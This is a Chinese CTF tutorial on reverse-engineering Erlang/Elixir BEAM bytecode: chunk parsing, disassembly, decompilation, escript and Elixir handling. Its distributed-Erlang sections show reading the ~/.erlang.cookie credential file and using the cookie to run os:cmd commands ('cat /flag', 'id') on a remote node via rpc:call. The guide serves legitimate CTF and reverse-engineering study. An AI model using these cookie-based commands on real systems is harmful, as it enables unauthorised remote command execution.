---
title: CTF Reverse - Erlang/Elixir BEAM 字节码与 OTP 逆向
categories: ["reverse"]
topics:
  - "BEAM 文件格式（FOR1/BEAM chunk）"
  - "beam_disasm 反汇编"
  - "BEAM 寄存器机指令编码"
  - "dbgi / abstract_code 反编译"
  - "Elixir elixir_v1 与宏展开"
  - "escript 与 release 打包"
  - "gen_server 状态机还原"
  - "Erlang distribution cookie"
signals:
  - "46 4F 52 31 后跟 42 45 41 4D（FOR1 + BEAM）"
  - "文件后缀 .beam / .escript / .ez / .app"
  - "目录里出现 _build、ebin、releases、sys.config"
  - "脚本首行 #! /usr/bin/env escript"
  - "反汇编里出现 func_info、select_val、call_ext"
  - "模块名带 Elixir. 前缀或出现 __info__"
  - "配置或启动脚本里出现 -setcookie / .erlang.cookie"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Reverse - Erlang/Elixir BEAM 字节码与 OTP 逆向

> **适用版本**：Erlang/OTP 20–28（AtU8 原子 chunk、StrT 并入 Code 之后的布局），Elixir 1.10–1.18；OTP 19 及以下格式差异较大，需实测
> **最后更新**：2026-12-09
> **覆盖**：IFF 容器与 chunk 表、寄存器机指令编码、栈帧与调用约定、dbgi/abstract_code 反编译、Elixir 的 elixir_v1 与宏展开、escript/release 打包、OTP 运行时与 cookie 取证
> **参考**：OTP 官方 `beam_lib`/`escript` 文档、`lib/compiler/src/beam_disasm.erl` 源码、Learn You Some Erlang、Erlang 分布式协议文档

**与既有文章的分工**：`reverse-js-engine-bytecode.md`、`reverse-ruby-mruby.md` 覆盖 JS 与 Ruby 字节码；本文专攻 BEAM VM 这一独特寄存器机模型，库内无 Erlang/Elixir 专文。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**信号一：文件头是 IFF 容器，不是 ELF/Mach-O。** BEAM 沿用 EA-IFF-85 风格：偏移 0 是 `FOR1`（`46 4F 52 31`），接着 4 字节**大端**总长度，再是 `BEAM`（`42 45 41 4D`），之后全是 chunk。每个 chunk 是「4 字节 ID + 4 字节大端长度 + 数据 + 奇数长度补 1 字节填充」。所以 `file` 只会说 `data`，必须自己按 IFF 走。

```bash
xxd -l 32 ./chall.beam; file ./chall
grep -abo 'FOR1' ./blob.bin | head      # 从大文件里定位内嵌 BEAM
head -3 ./chall.escript; unzip -l ./chall.escript 2>/dev/null | head
```

**信号二：chunk 名单直接决定路线。** 常见 chunk：`AtU8`（OTP 20+ 的 UTF-8 原子表，旧版叫 `Atom`）、`Code`（字节码，头部含指令集版本/opcode 上限/标签数/函数数）、`StrT`（字符串表，OTP 20 起并入 `Code`，旧文件仍是独立 chunk）、`ImpT`（导入 MFA）、`ExpT`（导出）、`LocT`（本地函数）、`FunT`（匿名函数）、`LitT`（字面量，`term_to_binary` 压缩产物）、`AttrT`（模块属性）、`CInf`（编译器与选项）、`Dbgi`（调试信息）、`Line`（行号表）、`Meta`（编译器元数据）。Elixir 额外写 `ExCk`（编译期检查）、`ExDc`（文档，早期版本用过 `Docs`，需实测）。

**信号三：escript 是「带 shebang 的 BEAM 包」。** 首行 `#! /usr/bin/env escript`、可选 `%%!` 参数行、一个 `main/1`；也可以是 zip 归档（注释字段为 `escript`），用 `escript:extract/2` 或直接 `unzip` 拆出内层 `*.beam`，`mix escript.build` 产出的就是这类。

**信号四：只剩 `_build` 的 Elixir 工程。** `_build/dev/lib/<app>/ebin/Elixir.Foo.beam` 是编译产物，源 `.ex` 可能已删。Elixir 模块在 BEAM 里是 `Elixir.Foo.Bar` 原子，导出带 `__info__/1`、`module_info/0,1`，是最快判据。

**信号五：OTP 节点与 cookie。** 题目给 `vm.args`（`releases/<vsn>/vm.args`）、脚本里出现 `-name`/`-sname`/`-setcookie`，或容器里存在 `~/.erlang.cookie`（Windows 为 `%USERPROFILE%\.erlang.cookie`），考点多半是「拿 cookie 连节点执行 `os:cmd/1`」，不是静态逆向。

| 观察点 | 命令 | 结论 |
| --- | --- | --- |
| `46 4F 52 31` | `xxd -l 4` | BEAM 文件，按 IFF 走 |
| 只有 `BEAM` 无 `FOR1` | `xxd -l 16` | 被截断或内嵌切片，回到上一级容器找起点 |
| `AtU8` 存在 | chunk 列表 | OTP 20+，原子 UTF-8 编码 |
| `Dbgi` 可解 | `beam_lib:chunks(F,[abstract_code])` | 能直接反编译出源码 |
| `Dbgi` 为 `no_abstract_code` | 同上 | 编译时 `+no_debug_info`，只能反汇编 |
| `ExCk` / `ExDc` | `beam_lib:chunks(F,[<<"ExCk">>])` | Elixir 产物，走 Elixir 路线 |
| 首行 `#!` + `%%!` | `head -3` | escript，先拆内层 beam 或直接跑 |
| `_build`/`releases` | `ls` | 工程残留，找 `sys.config` 与 `vm.args` |

Triage 决策（按序命中即停）：

1. `Dbgi` 里有 abstract code → 直接反编译成源码，跳过反汇编（成本最低、语义最准）。
2. 无调试信息但 `Code` 完整 → `beam_disasm` 反汇编，按寄存器机语义手工还原。
3. 是 escript / `.ez` / release → 先拆包拿到内层 `.beam`，回到 1 或 2。
4. 是 Elixir 产物且带调试信息 → `elixir_v1` → 展开后 AST → `Macro.to_string`。
5. 只有二进制 blob、找不到 `FOR1` → `grep -abo` 定位，或按 chunk ID 字符串反推起点。
6. 题目给了节点名/cookie/4369 端口 → 转分布式路线，静态分析只用来确认 MFA。
7. 都不成立且文件高熵 → 怀疑整块加密，先找 loader 里的解密函数（`crypto:exor`、`crypto:decrypt` 的高频调用）。

## 核心知识点

### 1. IFF 容器与 chunk 表解析

chunk 表是明文，先打表再决定读哪个。注意对齐：长度字段只是数据长度，下一 chunk 起点是 `off + 8 + size + (size & 1)`。

```python
import struct

def chunk_table(path):
    d = open(path, 'rb').read()
    assert d[:4] == b'FOR1', d[:4]
    total = struct.unpack('>I', d[4:8])[0]
    assert d[8:12] == b'BEAM', d[8:12]
    end, off, out = min(len(d), 8 + total), 12, []
    while off + 8 <= end:
        cid = d[off:off + 4].decode('latin-1')
        size = struct.unpack('>I', d[off + 4:off + 8])[0]
        out.append((cid, off + 8, size))
        off += 8 + size + (size & 1)
    return out, len(d), total

tbl, n, total = chunk_table('chall.beam')
for cid, off, size in tbl:
    print('%-6s off=%#08x size=%d' % (cid, off, size))
print('declared=%d actual=%d' % (total + 8, n))
```

失败分支：`FOR1` 断言失败说明文件被切过或嵌在别的容器里，改用 `grep -abo 'FOR1'` 找所有起点逐个试；`declared != actual` 说明被截断，只读现有 chunk 并在结论里标注不完整。

### 2. 原子表、字符串表与字面量

`AtU8` 纯明文，flag 片段常直接躺在里面（`'flag{...}'` 在 Erlang 里是合法原子）；`StrT` 与 `Code` 内的字符串表同样明文；`LitT` 是压缩过的 term，要解压再解码。

```erlang
1> {ok,{_,[{atoms,A},{strings,S}]}}=beam_lib:chunks("chall.beam",[atoms,strings]),
1> [X || X <- A++S, is_list(X) orelse byte_size(X) > 4].
2> {ok,{_,[{<<"LitT">>,Bin}]}}=beam_lib:chunks("chall.beam",[<<"LitT">>]),
2> io:format("~p~n",[binary_to_term(Bin)]).
```

失败分支：`binary_to_term` 抛 `badarg` 说明 LitT 不是裸 term，先 `zlib:uncompress/1` 再解；`chunks` 报 `missing_chunk` 说明 chunk 被剥掉，回反汇编路线。

### 3. Code chunk 与指令编码

BEAM 是**寄存器机**：参数/返回值走 `x0..x255`（前 N 个参数在 `x0..x(N-1)`，返回值也在 `x0`），栈帧槽 `y0..y255`，控制流用 `label` 编号而不是字节偏移。`Code` 头部依次是子块大小、指令集版本、opcode 最大值、label 数、函数数，之后才是代码区；每条指令是「1 字节 opcode + 按该 opcode 操作数签名编码的参数」（原子 = AtU8 索引，label/int = 定长或变长大端整数，`x`/`y` = 寄存器号），宽度由 `erts/emulator/beam/beam_makeops` 的操作数类型表决定，**跨 OTP 版本可能变化，需实测**。

不要手写解析器，直接用 OTP 自带实现：

```erlang
1> {beam_file, Mod, Exps, _Attrs, _CInf, Code} = beam_disasm:file("chall.beam"),
1> io:format("module=~p~nexports=~p~n",[Mod, Exps]).
```

典型 crackme 输出：

```text
{function, check, 1, 2}.
  {label,1}.
    {line,[{location,"chall.erl",7}]}.
    {func_info,{atom,chall},{atom,check},1}.
  {label,2}.
    {test,is_eq,{f,3},[{x,0},{integer,38}]}.
    {allocate,0,1}.
    {call_ext,2,{extfunc,erlang,byte,2}}.
```

失败分支：`beam_disasm` 只在「文件完整 + 当前 OTP 认识该指令集版本」时可用，用新 OTP 产出的文件喂旧 OTP 会 `function_clause` 崩——装同版本 OTP（`asdf`/`kerl`/官方 docker），或照 `beam_disasm` 的 opcode 表自己写最小解析器。

### 4. 栈帧、调用约定与 function_clause 匹配表

函数序言固定三件套：`func_info M F Arity`（声明身份，也是匹配失败的落点）、`allocate N M`（开 N 个 `y` 槽，M 是存活寄存器数）、`test_heap`/`init_yregs`（堆空间与 None 初始化）。调用分三类：`call`（本地 label）、`call_ext`（导入 MFA，参数个数 + `{extfunc,M,F,A}`）、`call_fun`/`apply`（动态派发，混淆最爱用）。

多子句函数会展平成 `test`/`select_val` 跳转链：

```text
  {label,2}.
    {test,is_integer,{f,4},[{x,0}]}.
    {select_val,{x,0},{f,4},{list,[{integer,1},{f,3},{integer,2},{f,5}]}}.
```

失败分支全部汇聚到一个只含 `func_info` 的块，由它抛 `function_clause`；**具体抛出点的指令序列随 OTP 版本略有差异，需实测**，但判据不变：不是所有 `test` 都以 `{f,N}` 结尾就是有缺省子句。若每个 label 只有 `jump` 和 `func_info`，说明匹配被优化成 `select_val` 整数表或 `select_tuple_arity`，去读 `{list,[...]}` 里的「值 → label」对。

### 5. 官方反编译路径：dbgi → abstract_code → 源码

`Dbgi` 存编译期 AST。`+debug_info`（`erlc +debug_info`，rebar3/mix 默认开）时 `beam_lib` 回调 `erl_abstract_code` 后端直接吐 AST；剥掉时返回 `no_abstract_code`。

```erlang
1> case beam_lib:chunks("chall.beam",[abstract_code]) of
1>   {ok,{_,[{abstract_code,{raw_abstract_v1,Forms}}]}} ->
1>       io:format("~s~n",[erl_prettypr:format(erl_syntax:form_list(Forms))]);
1>   {ok,{_,[{abstract_code,no_abstract_code}]}} -> io:format("stripped~n")
1> end.
2> {ok, Forms2} = decompile:beam("chall.beam").   %% debugger 应用，返回形态需实测
```

`decompile`（`lib/debugger`）是基于反汇编重构 AST 的实现，比 `erl_prettypr` 粗糙但剥了调试信息仍可用；两者对 `try` 与位语法（`bs_*` 族）的还原都一般。

失败分支：`decompile:beam/1` 报 `beam_disasm` 相关错误，多半是该 OTP 不认识新 opcode，降级为「反汇编 + 手工」；`raw_abstract_v1` 以外的标签（如 `abstract_v1`）是老格式，同一分支处理。

### 6. Elixir 专有：elixir_v1、宏展开与 ExCk

Elixir 模块同样是 BEAM：`-module` 属性是 `'Elixir.Chall'`。它的 `Dbgi` 不是 Erlang abstract format，而是 `{debug_info_v1, elixir_erl, {elixir_v1, Map, Specs}}`，`Map` 里 `:definitions` 是子句 AST 列表、`:attributes` 是模块属性、`:file`/`:line` 是位置。**宏在编译期已完全展开**，看不到 `use GenServer`/`defmacro` 的原形，只能看到展开后的调用；`@flag "..."` 注入的常量在 AST 里已是字面量。

```elixir
# 让 beam_lib 走 elixir_erl 后端，导出展开后的 Erlang AST
{:ok, {_, [{:abstract_code, {:raw_abstract_v1, forms}}]}} =
  :beam_lib.chunks(~c"Elixir.Chall.beam", [:abstract_code])
File.write!("out.erl", :erl_prettypr.format(:erl_syntax.form_list(forms)))
# 直接摸原始 elixir_v1
{:ok, {_, [{:debug_info, {:debug_info_v1, _be, data}}]}} =
  :beam_lib.chunks(~c"Elixir.Chall.beam", [:debug_info])
IO.inspect(data, limit: :infinity, printable_limit: :infinity)
```

失败分支：`{:missing_chunk, _, <<"Dbgi">>}` 说明编译时关了调试信息（`elixirc --no-debug-info`），只能反汇编；`elixir_v1` 字段名跨版本变过（`definitions` 元素是 map 还是 tuple 需实测），稳的做法是先 `IO.inspect` 再写解析。

### 7. 运行时取证：gen_server 状态机与 distribution cookie

`gen_server` 编译后是 `handle_call/3`、`handle_cast/2`、`handle_info/2`、`init/1` 四个回调加 `-behaviour` 属性；`case` 展开成 `select_val`（按消息原子索引跳转），状态是 `#state{}` 元组，更新走 `setelement/3`。题目要求「给一串状态迁移求终态」时，按 label 图重放即可。

cookie 是分布式 Erlang 的共享密钥，明文放在 `~/.erlang.cookie`（权限 400）；节点用 `-name a@host`/`-sname a` 启动并在 4369 起 epmd。拿到 cookie 后同网段可直接 `rpc:call/4`：

```erlang
1> erlang:set_cookie(node(), 'PASTED_COOKIE'),
2> net_adm:ping('chall@10.0.0.5').
pong
3> rpc:call('chall@10.0.0.5', os, cmd, ["cat /flag"]).
```

```bash
erl -sname pwn -setcookie 'PASTED_COOKIE' -noshell \
    -eval "io:format(\"~p~n\",[rpc:call('chall@10.0.0.5',os,cmd,[\"id\"])]), halt()."
```

失败分支：`pang` 说明 cookie 不对或 epmd 不通（先 `nc -vz host 4369`，再确认目标是 `-name` 还是 `-sname`）；能 `pong` 但 `rpc` 报 `badrpc`，说明 MFA 不存在或模块未加载，改 `rpc:call(N, erlang, apply, [M,F,A])`。

### 8. 对抗：no_debug_info、加密调试信息、loader 装载

三种常见对抗：`+no_debug_info`（`Dbgi` 消失或为 `no_abstract_code`）；`compile:file(Src, [encrypt_debug_info, {debug_info_key,"k"}])`（`Dbgi` 变密文，需 `{debug_info_key,K}` 才能解）；整文件加密后由 loader 在内存 `code:load_binary/3` 装载（静态分析全废，必须 hook 或断点 dump）。

```erlang
1> {ok,{_,[{abstract_code,AC}]}} =
1>     beam_lib:chunks("chall.beam",[abstract_code], [{debug_info_key,"secret"}]).
2> {module,M} = code:ensure_loaded(chall),
2> {M, code:which(M), erlang:function_exported(M, check, 1)}.
```

失败分支：返回 `{error,beam_lib,{key_missing_or_invalid,_}}` 说明密钥不对，去二进制里找字符串或 loader 的 `debug_info_key` 参数；`code:which/1` 返回 `preloaded`/`cover_compiled` 说明模块不在磁盘，只能内存 dump。

## 攻击链与解题流程

### Step 1：判容器、出 chunk 表

**目的**：确定是 BEAM/escript/归档，并知道哪些 chunk 可用。

**命令**：

```bash
xxd -l 16 ./chall; file ./chall
python3 -c "d=open('chall','rb').read();print(d[:12])"
```

**失败分支**：不是 `FOR1` 就按 escript/zip/ELF 处理（`head -3`、`unzip -l`、`binwalk`）；能读头但 chunk 名是乱码，说明偏移漏了对齐填充，回 §1 的解析器。

### Step 2：先扒明文，再谈反编译

**目的**：原子表、字符串表、字面量常直接含 flag 片段或提示，成本远低于反编译。

**命令**：

```bash
strings -n 4 ./chall.beam | grep -E 'flag|CTF|correct|wrong|input'
```

```erlang
1> {ok,{_,[{atoms,A},{strings,S}]}}=beam_lib:chunks("chall.beam",[atoms,strings]),
1> [X || X <- A++S, is_list(X) orelse byte_size(X) > 4].
```

**失败分支**：只有 `module_info`、`erlang` 之类内建名，说明字符串被拆成单字符或运行时拼接（`lists:append`、`iolist_to_binary`），转 Step 3 看构造逻辑。

### Step 3：反汇编并锁定入口

**目的**：找到 `main/1`（escript）或导出函数，建立函数清单。

**命令**：

```erlang
1> {beam_file,M,Exps,_,_,Code}=beam_disasm:file("chall.beam"),
1> io:format("module=~p~nexports=~p~n",[M,Exps]),
1> [io:format("~p/~p~n",[F,A]) || {function,F,A,_,_} <- Code].
```

**失败分支**：`beam_disasm` 崩在未知 opcode，装同版本 OTP 重试；导出表为空则入口在 `FunT` 的匿名函数里，按 `make_fun2` 的引用找。

### Step 4：优先反编译成源码

**目的**：拿到可读源码，省掉手工还原。

**命令**：

```bash
erl -noshell -eval '
  case beam_lib:chunks("chall.beam",[abstract_code]) of
    {ok,{_,[{abstract_code,{raw_abstract_v1,F}}]}} ->
        io:format("~s~n",[erl_prettypr:format(erl_syntax:form_list(F))]);
    {ok,{_,[{abstract_code,no_abstract_code}]}} -> io:format("STRIPPED~n")
  end, halt().'
```

**失败分支**：`STRIPPED` 就试 `decompile:beam/1`；仍失败回 Step 3 纯手工，重点盯 `test`/`select_val`/`call_ext`。

### Step 5：还原校验逻辑

**目的**：把「输入 → 判定」写成可逆的数学表达。

**命令**：

```text
%% 读反汇编时的四个抓手
%% 1) select_val 的 {list,[V,Label,...]}  → case / 模式匹配表
%% 2) call_ext 的 {extfunc,M,F,A}         → 库函数语义（binary:at/2、lists:reverse/1）
%% 3) bs_* 指令族                          → 位语法 <<A:8,B:8>> 的切分
%% 4) gc_bif2 + {f,Label}                  → 算术 + 失败跳转（即 guard）
```

**失败分支**：出现大量 `apply`/`call_fun` 说明动态派发（模块名/函数名运行时拼），回 Step 2 找拼接的原子，或动态跑一遍打印调用参数。

### Step 6：本地复跑与验证

**目的**：能跑出预期结果才算解出。

**命令**：

```bash
erl -pa ./ebin -noshell -eval 'io:format("~p~n",[chall:check("test")]), halt().'
escript ./chall.escript 'test'
```

```erlang
%% 改常量后重编译比对（patching 路线）
1> {ok,{_,[{abstract_code,{raw_abstract_v1,F}}]}}=beam_lib:chunks("chall.beam",[abstract_code]),
1> compile:forms(F,[return_errors,debug_info]).
```

**失败分支**：`undef` 说明函数没导出或模块名不对（Elixir 写 `'Elixir.Chall':check/1`）；`badarg` 说明参数类型与 `test` 指令期望不符，回 Step 5。

### Step 7：分布式场景收尾

**目的**：考点在 OTP 节点时，从「读代码」切到「连节点」。

**命令**：

```bash
tr -d '\n' < ~/.erlang.cookie; echo
nc -vz 10.0.0.5 4369
erl -sname pwn -setcookie "$(tr -d '\n' < ~/.erlang.cookie)" -noshell \
    -eval "io:format(\"~p~n\",[net_adm:ping('chall@10.0.0.5')]), halt()."
```

**失败分支**：`pang` 先核对 cookie 内容与目标 `vm.args`；`pong` 但 `rpc` 失败，先 `rpc:call(N, erlang, node, [])` 验链路，再用 `os:cmd/1` 取 flag。

## 常见变体与绕过

| 变体 | 题面特征 | 处理方式 |
| --- | --- | --- |
| 剥调试信息 | `Dbgi` 缺失或 `no_abstract_code` | 反汇编 + `decompile:beam/1` |
| 加密调试信息 | `Dbgi` 为密文，报 `key_missing_or_invalid` | 找 `debug_info_key`，带 key 重读 |
| 整文件加密 + loader | 无 `FOR1`，运行时 `code:load_binary` | hook 该函数或内存 dump |
| escript 归档 | shebang + zip 结构 | `escript:extract/2` 或 `unzip` |
| Elixir release | `releases/*/`、`sys.config`、`vm.args` | 读配置拿 cookie/端口，再进 `_build` 找 beam |
| 单字符拼接 | 字符串表无有效串 | 跟 `lists:append`/`iolist_to_binary` 构造链 |
| 动态派发 | 大量 `apply`/`call_fun` | 动态跑并打印参数，或还原原子拼接 |
| 伪造 Atom 干扰 | 原子表塞满 `flag{` 假串 | 以 `select_val` 里实际参与比较的常量为准 |

## 工具与脚本模板

```bash
erl -noshell -eval 'io:format("~p~n",[beam_disasm:file("chall.beam")]),halt().'
erl -noshell -eval 'io:format("~p~n",[beam_lib:chunks("chall.beam",[atoms,exports,attributes])]),halt().'
unzip -o ./chall.escript -d ./x && ls ./x
```

```erlang
#!/usr/bin/env escript
%%! -pa ebin
main([File]) ->
    {beam_file, M, _E, _A, _C, Code} = beam_disasm:file(File),
    io:format("module ~p~n", [M]),
    [io:format("~n=== ~p/~p ===~n~p~n", [F, Ar, Is])
     || {function, F, Ar, _Entry, Is} <- Code],
    halt(0).
```

```elixir
# 导出「展开后的源码」，用于人工核对
path = ~c"Elixir.Chall.beam"
{:ok, {_, [{:abstract_code, {:raw_abstract_v1, forms}}]}} =
  :beam_lib.chunks(path, [:abstract_code])
File.write!("out.erl", :erl_prettypr.format(:erl_syntax.form_list(forms)))
```

## 易错点与验证

| 易错点 | 现象 | 纠正 |
| --- | --- | --- |
| 把 BEAM 当 ELF 解析 | `readelf` 报错、`file` 只给 data | 按 IFF 走，先读 `FOR1` 总长再切 chunk |
| 忘记 chunk 对齐填充 | 第二个 chunk 起全是乱码 | 下一偏移加 `size & 1` |
| 用旧 OTP 解新文件 | `beam_disasm` 崩在未知 opcode | 装同版本 OTP，或照 opcode 表自解析 |
| 把 `x`/`y` 当栈偏移 | 控制流画不通 | `x` 是寄存器（参数/返回值），`y` 是栈帧槽 |
| 把 `func_info` 当普通标签 | 以为有隐藏分支 | 它是子句入口 + `function_clause` 落点 |
| 以为宏还能看到 | Elixir 反编译无 `defmacro` 痕迹 | 宏编译期展开，只能看展开结果 |
| 忽略 `Elixir.` 前缀 | `undef` 找不到模块 | 模块原子是 `'Elixir.Name'` |
| cookie 带尾换行 | `net_adm:ping` 返回 `pang` | `tr -d '\n'` 去换行，别用引号包换行 |
| 只连 `-sname` 短名 | 跨机 `pang` | `-sname` 仅同域有效，跨网段用 `-name` |

**验证三件套**：反汇编的函数/arity 与 `exports` chunk 一致；还原的代码能 `compile:forms/1` 返回 `{ok,Mod,Bin}`；求出的输入喂原始 `chall:check/1`（或 `escript ./chall.escript input`）得到与题面一致的输出。

## 进阶方向

- `LitT`/`Meta` chunk 完整解析：把编译期字面量与元数据（源码路径、`-vsn`）自动导出成 JSON。
- BEAM 的 SSA 中间表示：`beam_ssa` 系列 opt pass 的输出比线性字节码更接近源码，可做反编译中间层。
- 旧 OTP（19 及以下）`Atom`/独立 `StrT` 布局的兼容解析器。
- 分布式协议手工实现：不依赖 `erl`，用 Python 复刻 epmd + handshake，直接对节点发 `os:cmd`。
- 结合 `code:load_binary/3` 内存 dump 处理 loader 加密题目。

## 参考来源

1. https://www.erlang.org/doc/apps/stdlib/beam_lib.html — Erlang/OTP `beam_lib` 官方文档（chunk 读取与 abstract_code），访问于 2026-12-09
2. https://www.erlang.org/doc/apps/stdlib/escript.html — Erlang/OTP `escript` 官方文档（shebang、`%%!` 参数、归档形态），访问于 2026-12-09
3. https://github.com/erlang/otp/blob/master/lib/compiler/src/beam_disasm.erl — OTP 反汇编器源码（opcode 表与操作数编码的权威出处），访问于 2026-12-09
4. https://github.com/erlang/otp/blob/master/lib/stdlib/src/beam_lib.erl — `beam_lib` 源码（chunk ID 与 debug_info 后端回调），访问于 2026-12-09
5. https://learnyousomeerlang.com/ — Learn You Some Erlang（寄存器机与 OTP 行为模式），访问于 2026-12-09
6. https://www.erlang.org/doc/apps/erts/erl_dist_protocol.html — Erlang 分布式协议（cookie 与 handshake），访问于 2026-12-09
7. https://www.erlang.org/doc/system/distributed.html — Distributed Erlang 手册（节点命名与 epmd），访问于 2026-12-09
8. https://hexdocs.pm/elixir/Macro.html — Elixir `Macro` 文档（AST 结构与 `to_string`），访问于 2026-12-09
